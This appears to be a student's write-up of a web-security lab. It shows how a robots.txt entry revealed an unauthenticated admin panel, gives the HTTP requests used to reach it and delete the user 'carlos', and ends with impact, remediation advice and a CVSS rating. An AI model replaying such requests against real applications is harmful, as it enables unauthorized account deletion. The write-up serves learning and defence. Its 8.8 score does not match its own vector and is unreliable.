# Unprotected Admin Functionality

**Name:** Siddharth R  
**Roll:** 23BCS10076  

## Description

The application exposes an administrative interface without enforcing authentication or authorization controls. Sensitive administrative functionality is directly accessible to any user who discovers the administrative endpoint.

The location of the admin panel is disclosed through the application's `robots.txt` file. Although `robots.txt` is intended to guide search engine crawlers, it should not be used to hide sensitive functionality.

An attacker can access the administrative interface and perform privileged actions without requiring authentication. In this lab, the vulnerability is exploited to access the admin panel and delete the user account `carlos`.

---



## Steps to Exploit

1. Navigate to the application.
2. Access the robots.txt file by appending:

```text
/robots.txt
```

to the application URL.

3. Review the contents of the file.
4. Observe that the `Disallow` directive reveals the administrative endpoint.

Example:

```text
User-agent: *
Disallow: /administrator-panel
```

5. Browse directly to the disclosed administrative path:

```text
/administrator-panel
```

6. Observe that the administrative interface is accessible without authentication.
7. Locate the user management functionality.
8. Delete the user:

```text
carlos
```

9. The lab is solved successfully.

---

## Proof of Concept

![alt text](image.png)


### robots.txt Disclosure

```http
GET /robots.txt HTTP/1.1
```

### Response

```text
User-agent: *
Disallow: /administrator-panel
```

### Administrative Interface Access

```http
GET /administrator-panel HTTP/1.1
```

### Administrative Action

```http
GET /administrator-panel/delete?username=carlos HTTP/1.1
```

### Result

```text
Administrative panel accessed successfully.
User carlos deleted successfully.
```

The application allows unrestricted access to privileged functionality.

---

## Impact

- Unauthorized access to administrative functionality.
- Privilege escalation without authentication.
- Unauthorized modification or deletion of user accounts.
- Exposure of sensitive administrative operations.
- Potential compromise of the entire application.
- Loss of confidentiality and integrity of administrative functions.

---

## Mitigation / Remediation

1. Require authentication for all administrative interfaces.
2. Implement robust server-side authorization checks.
3. Apply role-based access control (RBAC).
4. Never rely on obscurity or robots.txt for security.
5. Remove sensitive endpoints from publicly accessible resources.
6. Conduct regular access-control reviews and security assessments.
7. Follow the principle of least privilege.

---

## CVSS Score

**CVSS v3.1 Score: 8.8 (High)**

**Vector:**

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N
```

## CVSS Justification

**Attack Vector:** Network (Exploitable remotely through web requests)

**Attack Complexity:** Low (Administrative endpoint disclosed publicly)

**Privileges Required:** None (No authentication required)

**User Interaction:** None (No victim interaction required)

**Scope:** Unchanged (Impact remains within the application)

**Confidentiality Impact:** High (Access to sensitive administrative information)

**Integrity Impact:** High (Ability to modify and delete application data)

**Availability Impact:** None (No direct service disruption observed)

---

## Conclusion

The application exposes administrative functionality without enforcing authentication or authorization controls. Because the administrative endpoint is disclosed through the robots.txt file, attackers can easily discover and access privileged functionality. Proper authentication, authorization, and access-control mechanisms must be implemented to secure administrative interfaces.
